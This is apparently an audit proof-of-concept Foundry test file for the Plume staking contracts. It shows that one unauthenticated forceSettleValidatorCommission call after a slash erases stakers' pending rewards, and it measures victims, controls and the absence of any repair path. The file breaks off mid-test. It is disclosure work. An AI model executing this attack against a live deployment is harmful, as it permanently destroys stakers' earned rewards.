// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

/**
 * @title  Self-contained Foundry PoC — finding #3, "forceSettleValidatorCommission
 *         permanently erases the staker rewards of a slashed validator for the cost
 *         of one gas-only transaction".
 *
 * HOW TO USE (drop-in, no other file needed):
 *   1. Place this file in the `test/` directory of the Plume staking repository
 *      (the repo whose `src/` directly contains `PlumeStaking.sol`, `facets/`, `lib/`),
 *      next to the other test files.
 *   2. Run (the `--via-ir` flag is REQUIRED — the protocol sources themselves do not
 *      compile on solc's legacy pipeline, failing with "Stack too deep" at
 *      src/lib/PlumeRewardLogic.sol:906; the repo's own build/test commands use --via-ir):
 *         forge test --match-contract ForceSettleImpactPoC -vv --via-ir
 *      Alternatively, set `via_ir = true` under [profile.default] in foundry.toml
 *      and run plain `forge test --match-contract ForceSettleImpactPoC -vv`.
 *   3. Expected: 8 passed —
 *         test_BEFORE_NoAttack_SlashedValidatorStakersGetPaid
 *         test_AFTER_Attack_StakerRewardsPermanentlyErased
 *         test_AFTER_Attack_VictimScope_CaughtUpPointersLose_StalePointersRebuiltInFull
 *         test_AFTER_Attack_NoGovernanceRepair
 *         test_REALISTIC_BusyValidator_NewestStakerLosesEverything
 *         test_CONTROL_InactiveValidatorIsSafe
 *         test_NoAdminPathRestoresRewards
 *         test_SCOPE_PreSlashSettlement_LeavesEveryoneStale_NoVictims
 *
 * Finding (#3): `ValidatorFacet.forceSettleValidatorCommission` (ValidatorFacet.sol:746) is
 * external and unauthenticated. After a validator is slashed — a normal protocol event that
 * stakers cannot influence — ANY address can call it. It routes into
 * `PlumeRewardLogic.updateRewardPerTokenForValidator`, whose slashed branch (PlumeRewardLogic.sol:146)
 * advances `validatorLastUpdateTimes` to `block.timestamp` WITHOUT accruing the pending
 * [lastUpdate, slashedAt) segment. That timestamp is exactly what the lazy compensation in
 * `calculateRewardsWithCheckpoints` (PlumeRewardLogic.sol:400-415) uses to build the reward
 * per token for stakers of a slashed validator. With the pointer advanced past the slash, the
 * builder produces no tail segment, and the gate in `_calculateRewardsCore`
 * (PlumeRewardLogic.sol:270-274) returns zero for every dependent claim.
 *
 * Impact shown end-to-end, BEFORE (no attack) vs AFTER (attack):
 *   BEFORE — stakers of the slashed validator are paid their full pre-slash accrual (net of
 *            commission) and the treasury is debited accordingly.
 *   AFTER  — the same stakers claim exactly 0, forever (tested +1 year), the `earned()` view
 *            reads 0, the treasury keeps the value with no claim path for anyone, and the
 *            attacker needed no role, no stake and no token — only gas for one transaction.
 *
 * Victim scope (measured, see the scope test): what dies is the entitlement of every staker
 * whose paid pointer has caught up with the stored cumulative — anyone who interacted
 * (claim/stake/unstake/accrue) at or after the last settlement. Stakers with stale pointers
 * are rebuilt from rate checkpoints by the segment loop and lose nothing. In the common
 * quiet-validator case where NO settlement has occurred since the rate was set, every
 * staker's pointer is caught up, so ALL of them lose EVERYTHING at once.
 *
 * Realistic scenario:
 *   - 3 victims staking on validator V1: alice 100 ETH, bob 300 ETH, carol 200 ETH
 *   - 1 control staker on healthy validator V2: dave 150 ETH
 *   - 30 days of reward accrual at rate 1e12 (REWARD_PRECISION 1e18), 10% validator commission
 *   - treasury funded with 1,000,000 RWD
 *   - V1 is slashed through the real governance path (unanimous vote of the other
 *     validator admins), not by a test shortcut.
 */

import {Test} from "forge-std/Test.sol";
import {console2} from "forge-std/console2.sol";
import {ERC1967Proxy} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";

import {PlumeStaking} from "../src/PlumeStaking.sol";
import {AccessControlFacet} from "../src/facets/AccessControlFacet.sol";
import {StakingFacet} from "../src/facets/StakingFacet.sol";
import {RewardsFacet} from "../src/facets/RewardsFacet.sol";
import {ValidatorFacet} from "../src/facets/ValidatorFacet.sol";
import {ManagementFacet} from "../src/facets/ManagementFacet.sol";
import {IERC2535DiamondCutInternal} from "../src/lib/vendor/solidstate-solidity/contracts/interfaces/IERC2535DiamondCutInternal.sol";
import {PlumeStakingRewardTreasury} from "../src/PlumeStakingRewardTreasury.sol";
import {ValidatorAlreadySlashed} from "../src/lib/PlumeErrors.sol";

/// @dev Minimal diamond interface used by this PoC (public surface only).
interface IPlume {
    function stake(uint16) external payable returns (uint256);
    function restake(uint16, uint256) external;
    function unstake(uint16) external returns (uint256);
    function unstake(uint16, uint256) external returns (uint256);
    function withdraw() external;
    function stakeOnBehalf(uint16, address) external payable returns (uint256);
    function restakeRewards(uint16) external returns (uint256);
    function amountStaked() external view returns (uint256);
    function amountCooling() external view returns (uint256);
    function amountWithdrawable() external view returns (uint256);
    function totalAmountStaked() external view returns (uint256);
    function getUserValidatorStake(address, uint16) external view returns (uint256);
    function setTreasury(address) external;
    function addRewardToken(address, uint256, uint256) external;
    function setRewardRates(address[] calldata, uint256[] calldata) external;
    function claim(address token, uint16 validatorId) external returns (uint256);
    function claim(address token) external returns (uint256);
    function earned(address, address) external view returns (uint256);
    function addValidator(
        uint16,
        uint256,
        address,
        address,
        string calldata,
        string calldata,
        address,
        uint256
    ) external;
    function setValidatorCommission(uint16, uint256) external;
    function setValidatorStatus(uint16, bool) external;
    function voteToSlashValidator(uint16, uint256) external;
    function requestCommissionClaim(uint16, address) external;
    function finalizeCommissionClaim(uint16, address) external returns (uint256);
    function getAccruedCommission(uint16, address) external view returns (uint256);
    function setMaxValidatorPercentage(uint256) external;
    function forceSettleValidatorCommission(uint16) external;
    function tokenRewardInfo(address) external view returns (uint256 rewardRate, uint256 lastUpdateTime);
    function getValidatorRewardRateCheckpoint(uint16, address, uint256)
        external view returns (uint256 timestamp, uint256 rate, uint256 cumulativeIndex);
    function getValidatorRewardRateCheckpointCount(uint16, address) external view returns (uint256);
}

/// @dev Admin surface used by the deployment harness.
interface IPlumeAdmin is IPlume {
    function owner() external view returns (address);
    function diamondCut(
        IERC2535DiamondCutInternal.FacetCut[] calldata facetCuts,
        address target,
        bytes calldata data
    ) external;
    function initializeAccessControl() external;
    function hasRole(bytes32 role, address account) external view returns (bool);
    function grantRole(bytes32 role, address account) external;
    function initializePlume(address, uint256, uint256, uint256, uint256) external;
    function adminCreateHistoricalRewardCheckpoint(uint16, address, uint256, uint256) external;
    function addHistoricalRewardToken(address) external;
    function adminClearValidatorRecord(address, uint16) external;
}

/// @dev Full OpenZeppelin ERC20 as the reward token — no hand-rolled transfer logic, so the
///      treasury's distribution path is exercised with production token semantics.
contract MockRewardToken is ERC20 {
    constructor() ERC20("Reward", "RWD") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

/**
 * @title Plume staking diamond exploit harness.
 * @dev Deploys the real diamond (unmodified sources), wires roles/treasury like production,
 *      seeds normal-flow state, then runs attacker scenarios with state-read assertions only.
 */
abstract contract PlumeExploitBase is Test {
    PlumeStaking internal diamond;
    PlumeStakingRewardTreasury internal treasuryImpl;
    ERC1967Proxy internal treasuryProxy;

    MockRewardToken internal rewardToken;
    address internal constant TREASURY = address(0x1111);
    address internal alice = makeAddr("alice");
    address internal bob = makeAddr("bob");
    address internal attacker = makeAddr("attacker");
    address internal vAdmin = makeAddr("vAdmin");
    address internal vWithdraw = makeAddr("vWithdraw");

    uint16 internal constant V1 = 1;
    uint16 internal constant V2 = 2;
    uint16 internal constant V3 = 3;

    address internal constant PLUME_NATIVE = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;

    uint256 internal constant DAY = 1 days;

    // roles (mirror PlumeRoles)
    bytes32 internal constant ADMIN_ROLE = keccak256("ADMIN_ROLE");
    bytes32 internal constant TIMELOCK_ROLE = keccak256("TIMELOCK_ROLE");
    bytes32 internal constant VALIDATOR_ROLE = keccak256("VALIDATOR_ROLE");
    bytes32 internal constant REWARD_MANAGER_ROLE = keccak256("REWARD_MANAGER_ROLE");

    function setUp() public virtual {
        diamond = new PlumeStaking();

        // ---- cut facets ----
        IERC2535DiamondCutInternal.FacetCut[] memory cuts = new IERC2535DiamondCutInternal.FacetCut[](5);

        bytes4[] memory acSels = new bytes4[](7);
        acSels[0] = AccessControlFacet.initializeAccessControl.selector;
        acSels[1] = AccessControlFacet.hasRole.selector;
        acSels[2] = AccessControlFacet.getRoleAdmin.selector;
        acSels[3] = AccessControlFacet.grantRole.selector;
        acSels[4] = AccessControlFacet.revokeRole.selector;
        acSels[5] = AccessControlFacet.renounceRole.selector;
        acSels[6] = AccessControlFacet.setRoleAdmin.selector;
        cuts[0] = IERC2535DiamondCutInternal.FacetCut({
            target: address(new AccessControlFacet()),
            action: IERC2535DiamondCutInternal.FacetCutAction.ADD,
            selectors: acSels
        });

        bytes4[] memory stSels = new bytes4[](17);
        stSels[0] = StakingFacet.stake.selector;
        stSels[1] = StakingFacet.restake.selector;
        stSels[3] = StakingFacet.withdraw.selector;
        stSels[4] = StakingFacet.stakeOnBehalf.selector;
        stSels[5] = StakingFacet.restakeRewards.selector;
        stSels[6] = StakingFacet.amountStaked.selector;
        stSels[7] = StakingFacet.amountCooling.selector;
        stSels[8] = StakingFacet.amountWithdrawable.selector;
        stSels[9] = StakingFacet.stakeInfo.selector;
        stSels[10] = StakingFacet.totalAmountStaked.selector;
        stSels[11] = StakingFacet.totalAmountCooling.selector;
        stSels[12] = StakingFacet.totalAmountWithdrawable.selector;
        stSels[13] = StakingFacet.totalAmountClaimable.selector;
        stSels[14] = StakingFacet.getUserValidatorStake.selector;
        stSels[15] = StakingFacet.getUserCooldowns.selector;
        // overloaded unstake selectors spelled out explicitly
        stSels[16] = bytes4(keccak256("unstake(uint16,uint256)"));
        stSels[2] = bytes4(keccak256("unstake(uint16)"));
        cuts[1] =
            IERC2535DiamondCutInternal.FacetCut({target: address(new StakingFacet()), action: IERC2535DiamondCutInternal.FacetCutAction.ADD, selectors: stSels});

        bytes4[] memory rwSels = new bytes4[](12);
        rwSels[0] = RewardsFacet.setTreasury.selector;
        rwSels[1] = RewardsFacet.addRewardToken.selector;
        rwSels[2] = RewardsFacet.setRewardRates.selector;
        rwSels[3] = bytes4(keccak256("claim(address,uint16)"));
        rwSels[4] = bytes4(keccak256("claim(address)"));
        rwSels[5] = RewardsFacet.claimAll.selector;
        rwSels[6] = RewardsFacet.earned.selector;
        rwSels[7] = RewardsFacet.getPendingRewardForValidator.selector;
        rwSels[8] = RewardsFacet.getTreasury.selector;
        rwSels[9] = RewardsFacet.tokenRewardInfo.selector;
        rwSels[10] = RewardsFacet.getValidatorRewardRateCheckpoint.selector;
        rwSels[11] = RewardsFacet.getValidatorRewardRateCheckpointCount.selector;
        cuts[2] = IERC2535DiamondCutInternal.FacetCut({target: address(new RewardsFacet()), action: IERC2535DiamondCutInternal.FacetCutAction.ADD, selectors: rwSels});

        bytes4[] memory vaSels = new bytes4[](10);
        vaSels[0] = ValidatorFacet.addValidator.selector;
        vaSels[1] = ValidatorFacet.setValidatorCommission.selector;
        vaSels[2] = ValidatorFacet.setValidatorStatus.selector;
        vaSels[3] = ValidatorFacet.voteToSlashValidator.selector;
        vaSels[4] = ValidatorFacet.requestCommissionClaim.selector;
        vaSels[5] = ValidatorFacet.finalizeCommissionClaim.selector;
        vaSels[6] = ValidatorFacet.getAccruedCommission.selector;
        vaSels[7] = ValidatorFacet.getUserValidators.selector;
        vaSels[8] = ValidatorFacet.getActiveValidatorCount.selector;
        vaSels[9] = ValidatorFacet.forceSettleValidatorCommission.selector;
        cuts[3] =
            IERC2535DiamondCutInternal.FacetCut({target: address(new ValidatorFacet()), action: IERC2535DiamondCutInternal.FacetCutAction.ADD, selectors: vaSels});

        bytes4[] memory mgSels = new bytes4[](5);
        mgSels[0] = ManagementFacet.setMaxValidatorPercentage.selector;
        mgSels[1] = ManagementFacet.getMinStakeAmount.selector;
        mgSels[2] = ManagementFacet.adminCreateHistoricalRewardCheckpoint.selector;
        mgSels[3] = ManagementFacet.addHistoricalRewardToken.selector;
        mgSels[4] = ManagementFacet.adminClearValidatorRecord.selector;
        cuts[4] =
            IERC2535DiamondCutInternal.FacetCut({target: address(new ManagementFacet()), action: IERC2535DiamondCutInternal.FacetCutAction.ADD, selectors: mgSels});

        diamond.diamondCut(cuts, address(0), "");

        // ---- initialize ----
        IPlumeAdmin(address(diamond)).initializeAccessControl();
        IPlumeAdmin(address(diamond)).grantRole(TIMELOCK_ROLE, address(this));
        IPlumeAdmin(address(diamond)).grantRole(VALIDATOR_ROLE, address(this));
        IPlumeAdmin(address(diamond)).initializePlume(address(0), 1 ether, 10 days, 3 days, 5e17);

        IPlumeAdmin(address(diamond)).addValidator(V1, 1e17, makeAddr("vAdmin1"), vWithdraw, "", "", address(0), 0);
        IPlumeAdmin(address(diamond)).addValidator(V2, 1e17, vAdmin, vWithdraw, "", "", address(0), 0);
        IPlumeAdmin(address(diamond)).addValidator(V3, 0, makeAddr("vAdmin3"), vWithdraw, "", "", address(0), 0);

        // ---- treasury ----
        treasuryImpl = new PlumeStakingRewardTreasury();
        treasuryProxy =
            new ERC1967Proxy(address(treasuryImpl), abi.encodeCall(PlumeStakingRewardTreasury.initialize, (address(this), address(diamond))));
        vm.deal(address(treasuryProxy), 1_000_000 ether);

        rewardToken = new MockRewardToken();
        rewardToken.mint(address(treasuryProxy), 1_000_000 ether);

        PlumeStakingRewardTreasury(payable(address(treasuryProxy))).addRewardToken(PLUME_NATIVE);
        PlumeStakingRewardTreasury(payable(address(treasuryProxy))).addRewardToken(address(rewardToken));

        IPlumeAdmin(address(diamond)).setTreasury(address(treasuryProxy));

        // reward rates: 1e12 per token-second (scaled by REWARD_PRECISION=1e18)
        address[] memory tokens = new address[](1);
        uint256[] memory rates = new uint256[](1);
        tokens[0] = address(rewardToken);
        rates[0] = 1e12;
        IPlumeAdmin(address(diamond)).addRewardToken(address(rewardToken), 1e12, 1e15);
        IPlumeAdmin(address(diamond)).setRewardRates(tokens, rates);

        // seed normal-flow state
        vm.deal(alice, 1000 ether);
        vm.deal(bob, 1000 ether);
        vm.deal(attacker, 1000 ether);
        vm.startPrank(alice);
        IPlumeAdmin(address(diamond)).stake{value: 100 ether}(V1);
        vm.stopPrank();
        vm.startPrank(bob);
        IPlumeAdmin(address(diamond)).stake{value: 300 ether}(V1);
        vm.stopPrank();
        // NOTE: no warp here — every seed stake in this harness shares one timestamp,
        // which keeps the expected-value math in the tests below exact.
    }

    receive() external payable {}
}

contract ForceSettleImpactPoC is PlumeExploitBase {
    address internal carol = makeAddr("carol"); // victim #3, stakes on V1
    address internal dave = makeAddr("dave"); // control staker on healthy V2

    uint256 internal constant ACCRUAL = 30 days;
    uint256 internal constant RATE = 1e12; // mirrors setUp: reward rate per token-second

    /// @dev Seeds the additional stakers. setUp never warps, so all seed stakes (including
    ///      alice/bob in the base harness) share one timestamp and the expected-value math
    ///      below is exact — no time rewinding is needed.
    function setUp() public override {
        super.setUp();

        vm.deal(carol, 1000 ether);
        vm.deal(dave, 1000 ether);
        vm.startPrank(carol);
        IPlumeAdmin(address(diamond)).stake{value: 200 ether}(V1);
        vm.stopPrank();
        vm.startPrank(dave);
        IPlumeAdmin(address(diamond)).stake{value: 150 ether}(V2);
        vm.stopPrank();
    }

    // ---------------------------------------------------------------------------------------------
    // Helpers
    // ---------------------------------------------------------------------------------------------

    /// @dev V1 is slashed through the real path: unanimous voteToSlashValidator of the
    ///      admins of every OTHER validator (V2 and V3).
    function _slashV1() internal {
        IPlume p = IPlume(address(diamond));
        vm.prank(vAdmin); // V2's admin
        p.voteToSlashValidator(V1, block.timestamp + 1 days);
        vm.prank(makeAddr("vAdmin3")); // V3's admin (same deterministic address as in setUp)
        p.voteToSlashValidator(V1, block.timestamp + 1 days);
    }

    function _claim(address user, uint16 validatorId) internal returns (uint256 amount) {
        vm.prank(user);
        amount = IPlume(address(diamond)).claim(address(rewardToken), validatorId);
    }

    /// @dev Full-window (ACCRUAL) net reward owed to `staked` ETH, after 10% commission.
    function _expectedNet(uint256 staked) internal pure returns (uint256) {
        uint256 gross = (staked * ACCRUAL * RATE) / 1e18;
        uint256 commission = (gross * 1e17) / 1e18; // V1/V2 commission = 1e17 = 10%
        return gross - commission;
    }

    // ---------------------------------------------------------------------------------------------
    // BEFORE — the world without the attack: the lazy slashed-branch accrual pays everyone
    // ---------------------------------------------------------------------------------------------

    function test_BEFORE_NoAttack_SlashedValidatorStakersGetPaid() public {
        IPlume p = IPlume(address(diamond));

        vm.warp(block.timestamp + ACCRUAL); // 30 days of rewards accrue
        _slashV1(); // V1 slashed (unanimous validator vote)

        // What the staking UI would show a victim they are owed
        uint256 aliceOwed = p.earned(alice, address(rewardToken));
        assertGt(aliceOwed, 0, "BEFORE: earned view should show the entitlement");
        console2.log("BEFORE: earned() shows alice is owed (RWD):", aliceOwed);

        uint256 treasuryBefore = rewardToken.balanceOf(address(treasuryProxy));

        uint256 aliceGot = _claim(alice, V1);
        uint256 bobGot = _claim(bob, V1);
        uint256 carolGot = _claim(carol, V1);
        uint256 daveGot = _claim(dave, V2); // healthy validator, unaffected by the slash

        // Victims of the slash still collect their pre-slash rewards, net of 10% commission
        assertGt(aliceGot, 0, "BEFORE: alice must be paid");
        assertGt(bobGot, 0, "BEFORE: bob must be paid");
        assertGt(carolGot, 0, "BEFORE: carol must be paid");
        assertApproxEqRel(aliceGot, _expectedNet(100 ether), 1e15, "BEFORE: alice amount");
        assertApproxEqRel(bobGot, _expectedNet(300 ether), 1e15, "BEFORE: bob amount");
        assertApproxEqRel(carolGot, _expectedNet(200 ether), 1e15, "BEFORE: carol amount");
        assertApproxEqRel(daveGot, _expectedNet(150 ether), 1e15, "BEFORE: dave amount (V2)");

        // The treasury is debited by exactly what was paid out (all four claims)
        uint256 paid = aliceGot + bobGot + carolGot + daveGot;
        assertEq(
            rewardToken.balanceOf(address(treasuryProxy)),
            treasuryBefore - paid,
            "BEFORE: treasury must be debited by the payouts"
        );

        console2.log("BEFORE: total rewards delivered to slashed-V1 stakers (RWD):", paid);
        console2.log("BEFORE: dave's healthy-validator payout, unaffected (RWD):", daveGot);
        console2.log("BEFORE: alice's payout (RWD):", aliceGot);
    }

    // ---------------------------------------------------------------------------------------------
    // AFTER — the attack: one unauthenticated call and every pending reward is gone forever
    // ---------------------------------------------------------------------------------------------

    function test_AFTER_Attack_StakerRewardsPermanentlyErased() public {
        IPlume p = IPlume(address(diamond));

        vm.warp(block.timestamp + ACCRUAL); // same 30 days of accrual as the BEFORE test
        _slashV1(); // same slash event as the BEFORE test

        // NOTE: the attack below lands in the SAME block as the slash — in production the
        // attacker simply backruns the final slash-vote transaction; there is no race to win.

        // ---- The attacker is nobody: no role, no stake, no token ----
        IPlumeAdmin admin = IPlumeAdmin(address(diamond));
        assertFalse(admin.hasRole(ADMIN_ROLE, attacker), "attacker must not be admin");
        assertFalse(admin.hasRole(VALIDATOR_ROLE, attacker), "attacker must not be a validator");
        assertFalse(admin.hasRole(TIMELOCK_ROLE, attacker), "attacker must not be timelock");

        // ---- The attack: a single permissionless call, cost = gas only ----
        uint256 gasBefore = gasleft();
        vm.prank(attacker);
        p.forceSettleValidatorCommission(V1); // would revert if this were access controlled
        uint256 gasUsed = gasBefore - gasleft() + 21_000; // add intrinsic tx cost

        // ---- Storage-level proof of the corruption ----
        // tokenRewardInfo() exposes the newest validatorLastUpdateTimes across ALL validators.
        // Before the attack every validator's pointer sat at the stake timestamp; the ONLY
        // state change since is the attack on V1, so the jump to `now` IS V1's pointer,
        // advanced past the slash WITHOUT accruing anything:
        (, uint256 lastUpdate) = p.tokenRewardInfo(address(rewardToken));
        assertEq(lastUpdate, block.timestamp, "state: V1's lastUpdate pointer ran to now");

        // And V1's stored cumulative did NOT move with it: the newest checkpoint still
        // snapshots cumulativeIndex = 0 — nothing was ever persisted.
        uint256 lastCheckpointIdx = p.getValidatorRewardRateCheckpointCount(V1, address(rewardToken)) - 1;
        (,, uint256 cumIdx) = p.getValidatorRewardRateCheckpoint(V1, address(rewardToken), lastCheckpointIdx);
        assertEq(cumIdx, 0, "state: V1's stored cumulative never rose");

        // The same call on a HEALTHY validator is a legitimate settlement — no damage there
        vm.prank(attacker);
        p.forceSettleValidatorCommission(V2);

        // ---- Immediate impact: every slashed-validator staker claims exactly 0 ----
        // (no settlement ever advanced the stored cumulative in this scenario, so every
        // staker's paid pointer — 0 — equals it, and the gate zeroes ALL of them)
        assertEq(_claim(alice, V1), 0, "AFTER: alice must receive exactly 0");
        assertEq(_claim(bob, V1), 0, "AFTER: bob must receive exactly 0");
        assertEq(_claim(carol, V1), 0, "AFTER: carol must receive exactly 0");

        // The UI-level entitlement vanished too: earned() now reads 0 for the victims
        assertEq(p.earned(alice, address(rewardToken)), 0, "AFTER: earned view must read 0");
        assertEq(p.earned(bob, address(rewardToken)), 0, "AFTER: earned view must read 0");

        // ---- Blast radius: the healthy validator is untouched, the same attack call on it
        //      is merely a legitimate settlement ----
        uint256 daveGot = _claim(dave, V2);
        assertApproxEqRel(daveGot, _expectedNet(150 ether), 1e15, "AFTER: dave must be unaffected");
        console2.log("AFTER: dave's healthy-validator payout still paid (RWD):", daveGot);

        // ---- The loss is permanent: one year later, repeated claims, still 0 ----
        vm.warp(block.timestamp + 365 days);
        assertEq(_claim(alice, V1), 0, "AFTER: rewards must not resurrect after 1 year");
        assertEq(_claim(bob, V1), 0, "AFTER: rewards must not resurrect after 1 year");

        // ---- Final state: the victims' value sits in the treasury, claimable by no one ----
        uint256 treasuryAfterAttack = rewardToken.balanceOf(address(treasuryProxy));
        // no further claim can move it: every V1 staker's claim path returns 0 forever
        assertEq(_claim(alice, V1), 0);
        assertEq(
            rewardToken.balanceOf(address(treasuryProxy)),
            treasuryAfterAttack,
            "AFTER: no claim path can unlock the stuck rewards"
        );

        console2.log("AFTER: rewards delivered to slashed-V1 stakers (RWD):", uint256(0));
        console2.log("AFTER: RWD the victims lost forever, stuck in the treasury:", _expectedNet(600 ether));
        console2.log("AFTER: treasury RWD balance (context, includes dave's remainder):", treasuryAfterAttack);
        console2.log("AFTER: attacker gas used for the killing call (approx):", gasUsed);
        console2.log("AFTER: attacker cost at 10 gwei (wei):", gasUsed * 10 gwei);
    }

    // ---------------------------------------------------------------------------------------------
    // Victim scope — what the attack erases is the entitlement of every staker whose paid
    // pointer has caught up with the stored cumulative (they interacted at/after the last
    // settlement). Stakers with STALE pointers are rebuilt from the rate checkpoints and
    // lose nothing; stakers with CAUGHT-UP pointers lose their whole pending window. In the
    // no-settlement-at-all world of the test above, every pointer is caught up, so
    // everyone loses everything.
    // ---------------------------------------------------------------------------------------------

    function test_AFTER_Attack_VictimScope_CaughtUpPointersLose_StalePointersRebuiltInFull() public {
        IPlume p = IPlume(address(diamond));

        // Day 15: carol claims mid-flight. Her claim SETTLES validator V1 — the stored
        // cumulative advances to the 15-day mark AND carol's own paid pointer catches up to it.
        vm.warp(block.timestamp + ACCRUAL / 2);
        uint256 carolMidClaim = _claim(carol, V1);
        assertGt(carolMidClaim, 0, "mid-flight claim should pay");
        assertApproxEqRel(carolMidClaim, _expectedNet(200 ether) / 2, 1e15, "mid-flight amount");

        // Day 30: slash, then the same attack.
        vm.warp(block.timestamp + ACCRUAL / 2);
        _slashV1();
        vm.prank(attacker);
        p.forceSettleValidatorCommission(V1);

        // bob NEVER claimed since his stake: his paid pointer (0) is STALE — it sits below the
        // stored cumulative (15 days). The gate passes for him and the segment loop rebuilds
        // his ENTIRE [stake, slash] window from the rate checkpoints: he is not a victim.
        uint256 bobGot = _claim(bob, V1);
        assertApproxEqRel(bobGot, _expectedNet(300 ether), 1e15, "stale pointer must be paid in full");
        console2.log("SCOPE: bob (stale pointer, never claimed) paid in FULL (RWD):", bobGot);

        // carol's pointer was caught up by her mid-flight claim (paid == stored cumulative):
        // the gate now compares equal and returns zero — her [15d, 30d] pending window is
        // erased and can never be rebuilt.
        uint256 carolGot = _claim(carol, V1);
        assertEq(carolGot, 0, "carol's pending window must be erased");
        console2.log("SCOPE: carol (caught-up pointer) lost her pending window (RWD):", _expectedNet(200 ether) / 2);

        // alice never claimed either: stale pointer, paid in full as well
        uint256 aliceGot = _claim(alice, V1);
        assertApproxEqRel(aliceGot, _expectedNet(100 ether), 1e15, "alice (stale pointer) must be paid in full");
    }

    // ---------------------------------------------------------------------------------------------
    // No governance repair path exists once the attack has run
    // ---------------------------------------------------------------------------------------------

    function test_AFTER_Attack_NoGovernanceRepair() public {
        IPlume p = IPlume(address(diamond));
        IPlumeAdmin admin = IPlumeAdmin(address(diamond));

        vm.warp(block.timestamp + ACCRUAL);
        _slashV1();
        vm.prank(attacker);
        p.forceSettleValidatorCommission(V1);

        // The deployer/test contract holds ADMIN_ROLE (granted by initializeAccessControl).
        assertTrue(admin.hasRole(ADMIN_ROLE, address(this)), "harness must hold ADMIN_ROLE");

        // A slashed validator can never be reactivated: no admin path to restore the flow
        vm.expectRevert(abi.encodeWithSelector(ValidatorAlreadySlashed.selector, V1));
        p.setValidatorStatus(V1, true);

        // And the erased rewards stay zero for the victims
        assertEq(_claim(alice, V1), 0, "no governance action can restore the rewards");
    }

    // ---------------------------------------------------------------------------------------------
    // REALISTIC busy validator — the headline test above is the quiet-validator worst case,
    // but on a validator that settles regularly the same attack still erases the entitlement
    // of every NEWEST staker: `_initializeRewardStateForNewStake` (StakingFacet.sol:930) sets
    // a new staker's paid pointer to the cumulative at entry, so they are caught-up by
    // construction and lose their entire accrual since entry.
    // ---------------------------------------------------------------------------------------------

    function test_REALISTIC_BusyValidator_NewestStakerLosesEverything() public {
        // Day 20: erin stakes on the BUSY validator V1. Her stake settles V1's cumulative
        // to the 20-day mark (1_728_000s * 1e12 = 1.728e18) and sets her own paid pointer
        // to exactly that value — caught-up by construction.
        address erin = makeAddr("erin");
        address frank = makeAddr("frank"); // second staker, SAME settlement block as erin
        vm.deal(erin, 1000 ether);
        vm.deal(frank, 1000 ether);
        vm.warp(block.timestamp + 20 days);
        vm.startPrank(erin);
        IPlumeAdmin(address(diamond)).stake{value: 200 ether}(V1);
        vm.stopPrank();
        vm.startPrank(frank);
        IPlumeAdmin(address(diamond)).stake{value: 50 ether}(V1);
        vm.stopPrank();

        // Day 30: the usual slash, then one unauthenticated call.
        vm.warp(block.timestamp + 10 days);
        _slashV1();
        vm.prank(attacker);
        IPlume(address(diamond)).forceSettleValidatorCommission(V1);

        // Old stakers (stale pointers since day 0) are rebuilt in full by the segment loop.
        assertApproxEqRel(_claim(alice, V1), _expectedNet(100 ether), 1e15, "old staker alice");
        assertApproxEqRel(_claim(bob, V1), _expectedNet(300 ether), 1e15, "old staker bob");
        assertApproxEqRel(_claim(carol, V1), _expectedNet(200 ether), 1e15, "old staker carol");

        // The NEWEST stakers are caught-up by construction and lose 100% of their accrual
        // since entry (erin: 200e18 * 10d * 1e12 / 1e18 * 0.9 = 155.52e18 RWD). Everyone
        // who staked in the last settlement block is erased together — not a single-user
        // outlier.
        uint256 erinGot = _claim(erin, V1);
        assertEq(erinGot, 0, "the newest staker must lose everything since entry");
        uint256 frankGot = _claim(frank, V1);
        assertEq(frankGot, 0, "every staker of the last settlement block loses together");
        console2.log("BUSY: newest staker erin received (RWD):", erinGot);
        console2.log("BUSY: erin's 10-day accrual destroyed (RWD):", _expectedNet(200 ether) / 3); // 10 of 30 days
        console2.log("BUSY: frank (same settlement block) received (RWD):", frankGot);
        console2.log("BUSY: frank's 10-day accrual destroyed (RWD):", _expectedNet(50 ether) / 3);
    }

    // ---------------------------------------------------------------------------------------------
    // CONTROL inactive validator — the damage is SPECIFIC to the slashed path. A validator
    // deactivated via setValidatorStatus(false) IS settled first (ValidatorFacet.sol:272-283:
    // _settleCommissionForValidatorUpToNow runs while the validator is still active, then a
    // zero-rate checkpoint is created), so the same attacker call afterwards is harmless.
    // Only the slash path skips the settlement — that is the inconsistency.
    // ---------------------------------------------------------------------------------------------

    function test_CONTROL_InactiveValidatorIsSafe() public {
        // 30 days accrue, then the admin deactivates V1 through the normal path.
        vm.warp(block.timestamp + ACCRUAL);
        IPlumeAdmin(address(diamond)).setValidatorStatus(V1, false); // settles + zero-checkpoint

        // The same unauthenticated call on the INACTIVE validator — a harmless timestamp
        // update: the cumulative was already settled at deactivation.
        vm.prank(attacker);
        IPlume(address(diamond)).forceSettleValidatorCommission(V1);

        // Stakers of the inactive validator are paid in full — no loss on this path.
        uint256 aliceGot = _claim(alice, V1);
        assertGt(aliceGot, 0, "inactive-validator stakers must still be paid");
        assertApproxEqRel(aliceGot, _expectedNet(100 ether), 1e15, "inactive: alice paid in full");
        console2.log("CONTROL: inactive V1, alice paid in full after the same call (RWD):", aliceGot);
    }

    // ---------------------------------------------------------------------------------------------
    // Admin enumeration — no admin function can restore the erased rewards. The claim gate
    // compares the stored cumulative against the user's paid pointer, and no admin lever
    // raises the stored cumulative of a slashed validator: updateRewardPerTokenForValidator
    // always early-returns on the slashed branch, and rate checkpoints do not back-fill it.
    // ---------------------------------------------------------------------------------------------

    function test_NoAdminPathRestoresRewards() public {
        IPlume p = IPlume(address(diamond));
        IPlumeAdmin admin = IPlumeAdmin(address(diamond));

        vm.warp(block.timestamp + ACCRUAL);
        _slashV1();
        vm.prank(attacker);
        p.forceSettleValidatorCommission(V1);

        assertTrue(admin.hasRole(ADMIN_ROLE, address(this)), "harness must hold ADMIN_ROLE");

        // (1) Calling the settlement again as the admin repairs nothing.
        admin.forceSettleValidatorCommission(V1);

        // (2) The historical-checkpoint migration tool is reachable: addRewardToken already
        //     registers the token as historical (RewardsFacet.sol:176), so the admin
        //     back-fills a checkpoint directly. Still no repair.
        admin.adminCreateHistoricalRewardCheckpoint(V1, address(rewardToken), block.timestamp, 1e12);

        // (3) The admin also resets the reward rate — new rate checkpoints are created, but
        //     they do not raise the stored cumulative of a slashed validator.
